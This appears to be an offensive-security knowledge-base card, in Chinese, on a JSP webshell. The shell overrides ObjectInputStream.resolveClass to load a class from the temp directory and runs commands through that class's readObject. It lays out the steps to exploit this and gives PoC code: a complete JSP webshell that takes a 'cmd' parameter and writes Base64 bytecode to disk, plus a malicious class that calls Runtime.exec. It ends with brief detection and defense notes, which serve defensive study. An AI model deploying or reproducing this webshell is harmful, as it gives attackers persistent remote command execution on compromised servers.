---
id: web-java-deserialization-resolveclass-local-classloader-readobject-webshell
title: 重写 ObjectInputStream.resolveClass：反序列化时把本地临时目录的 class 用 URLClassLoader 载入，触发目标类 readObject 执行命令
type: scenario
domain: web
path: web/java/deserialization
technique: custom-resolveclass-local-classloader-readobject-exec
tags:
- java
- jsp
- webshell
- deserialization
- objectinputstream
- resolveclass
- classloader
- readobject
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T22:24:14+08:00'
  notes: 已对照原文核对（7393 第12节）：原文自定义 ObjectInputStream 重写 resolveClass，把 CMD 与 Base64 的 class 写入 java.io.tmpdir，再用 Class.forName(desc.getName(), false, URLClassLoader(file:tmp)) 加载，readObject 触发恶意类 readObject 执行命令、异常携带输出回显；卡片步骤一致。原文示例确有类名不一致（序列化流为 XXXX、落盘文件为 Threedr3am_12.class），卡内已在原理与边界注明需对齐类名/文件名/描述符，confidence medium 标注成立。路径 web/java/deserialization 合法、无来源字段。dedup 候选（resolveProxyClass 黑名单绕过、WebLogic readExternal、数组类二次反序列化）均为反序列化过滤绕过语境，不同于本卡的 JSP 自定义 resolveClass 加载本地类 webshell。
url: /docs/web/java/deserialization/web-java-deserialization-resolveclass-local-classloader-readobject-webshell/
draft: false
kb_aliases:
- resolveClass 重写 webshell
- ObjectInputStream resolveClass 加载本地 class
- 自定义 ObjectInputStream 反序列化 webshell
- URLClassLoader file: 临时目录加载
- readObject 触发命令执行
---

## 一句话结论

JSP webshell 里自定义 `ObjectInputStream` 并重写 `resolveClass`：先把请求中的命令与 Base64 的恶意 class 写到临时目录，再让 `resolveClass` 用 `URLClassLoader(new URL("file:" + tmp))` 按序列化流里的类名加载本地 class；随后 `readObject()` 触发的正是该类的 `readObject`，在其中执行命令——整条链不依赖目标类路径里已有的 gadget，字节码由攻击者在运行时落盘并加载。

## 原理

- **resolveClass 是反序列化的类入口**：`ObjectInputStream.readObject` 读取对象描述符后调用 `resolveClass(ObjectStreamClass desc)` 解析类；默认实现按名走系统类加载器，重写后可以任意决定从哪里加载。
- **本地落盘 + 文件类加载器**：重写里把 `desc.getName()` 之外的两样东西写入 `java.io.tmpdir`：命令文本（`CMD`）与 Base64 解码后的 `.class`；再用 `URLClassLoader(new URL[]{new URL("file:" + tmp + File.separator)})` 的 `Class.forName(name, false, loader)` 返回类。
- **readObject 触发**：序列化流里的对象一旦解析成该类，`readObject` 会调用其 `readObject(ObjectInputStream)`；恶意类的 `readObject` 读取 `CMD` 文件并 `Runtime.exec`，命令输出可直接抛异常携带或写进静态字段。
- **类名约束**：`resolveClass` 拿到的 `desc.getName()` 与磁盘上的类文件名必须一致（`<name>.class`），且类实现 `Serializable`、`serialVersionUID` 与流中一致；原文示例里序列化类名与落盘文件名存在不一致的命名瑕疵，实际利用时需把三者对齐（类名、文件名、序列化描述符）。
- **为什么不直接用自带类**：目标 classpath 可能没有可用 gadget、或被黑名单拦截；自写类 + 自定义 resolveClass 完全绕开目标已有的反序列化链，只依赖 JSP 执行环境本身。

## 触发条件

- 攻击者已在目标上获得 JSP/Java 代码执行（如 webshell），可现场写临时文件并构造 `ObjectInputStream`。
- `java.io.tmpdir` 可写，且允许 `URLClassLoader` 从 `file:` URL 加载 class（JDK 8 默认允许）。
- 序列化字节流的类名、落盘 `.class` 文件名与类内声明名三者一致，`serialVersionUID` 匹配。
- 无 `SecurityManager`/模块策略阻止 `Class.forName` 与文件加载。

## 利用步骤

1. 编写恶意类 `X implements Serializable`（`serialVersionUID` 固定），在 `readObject(ObjectInputStream in)` 中读取临时目录 `CMD` 文件并执行命令，把输出通过异常或静态字段带回。
2. 编译得到 `X.class`，Base64 后嵌入 JSP webshell；JSP 中把命令写到 `tmp/CMD`，把字节码写到 `tmp/X.class`。
3. 构造序列化流：用一个 `X` 实例序列化（或按格式手写 `rO0AB...`），请求 webshell 时把流 Base64 传入。
4. webshell 用自定义 `ObjectInputStream` 包装该流并调用 `readObject()`；`resolveClass` 用 `URLClassLoader(file:tmp)` 加载 `X`，随即触发 `X.readObject` 执行命令。
5. 命令输出可用 `catch (Throwable e) { e.getCause().getMessage(); }` 或静态字段回写响应。

## PoC

```jsp
<%@ page import="java.io.*, java.net.*, java.nio.file.*, java.util.Base64" %>
<%
  String cmd = request.getParameter("cmd");
  String tmp = System.getProperty("java.io.tmpdir");
  Files.write(Paths.get(tmp + File.separator + "CMD"), cmd.getBytes());
  Files.write(Paths.get(tmp + File.separator + "X.class"), Base64.getDecoder().decode("<Base64 的 X.class>"));
  class Custom extends ObjectInputStream {
    Custom(InputStream in) throws IOException { super(in); }
    @Override protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
      return Class.forName(desc.getName(), false, new URLClassLoader(new URL[]{new URL("file:" + tmp + File.separator)}));
    }
  }
  try {
    new Custom(new ByteArrayInputStream(Base64.getDecoder().decode("<Base64 的 X 序列化流>"))).readObject();
  } catch (Exception e) {
    response.getOutputStream().write(e.getCause().getMessage().getBytes());
  }
%>
```

```java
// X.java 核心：readObject 中执行 CMD
public class X implements Serializable {
  private static final long serialVersionUID = 1L;
  private void readObject(ObjectInputStream in) throws Exception {
    String cmd = new String(Files.readAllBytes(Paths.get(System.getProperty("java.io.tmpdir") + File.separator + "CMD")));
    Process p = Runtime.getRuntime().exec(cmd);
    // 读输出后 throw new RuntimeException(输出) 供 JSP 回显
  }
}
```

## 变体与关联

- 变体：不写盘，`resolveClass` 直接从请求/内存中的字节码 define 类（需自定义 ClassLoader 子类调用 `defineClass`）。
- 变体：触发点不限于 `readObject`——`readResolve`、`readExternal`、`validateObject` 等反序列化回调均可作为执行点。
- 关联：[[web-java-classloader-nashorn-scriptloader-installclass-webshell]]、[[web-java-rce-jsp-javac-runtime-compile-class-webshell]]（同文其他类加载路径）；通用反序列化机制见 [[web-java-deser-any-getter-jooq-convert-newinstance-spring-xml]] 等。
- 边界：临时目录不可写、`file:` URL 被禁用、类名/文件/流三者不一致、或安全策略限制反射/类加载时失效；原文示例的命名不一致需在实际利用时修正。

## 检测与防御

- 检测：JSP 中出现 `extends ObjectInputStream`、重写 `resolveClass`、`URLClassLoader(new URL("file:` 与 `java.io.tmpdir` 组合；临时目录出现 `.class`/`CMD` 文件；反序列化时从非预期路径加载类。
- 防御：禁止上传目录执行 JSP；`SecurityManager`/模块策略限制 `URLClassLoader` 加载 `file:` 与反射写文件；对 `resolveClass` 重写做静态检测；进程创建与临时目录写入做行为监控。
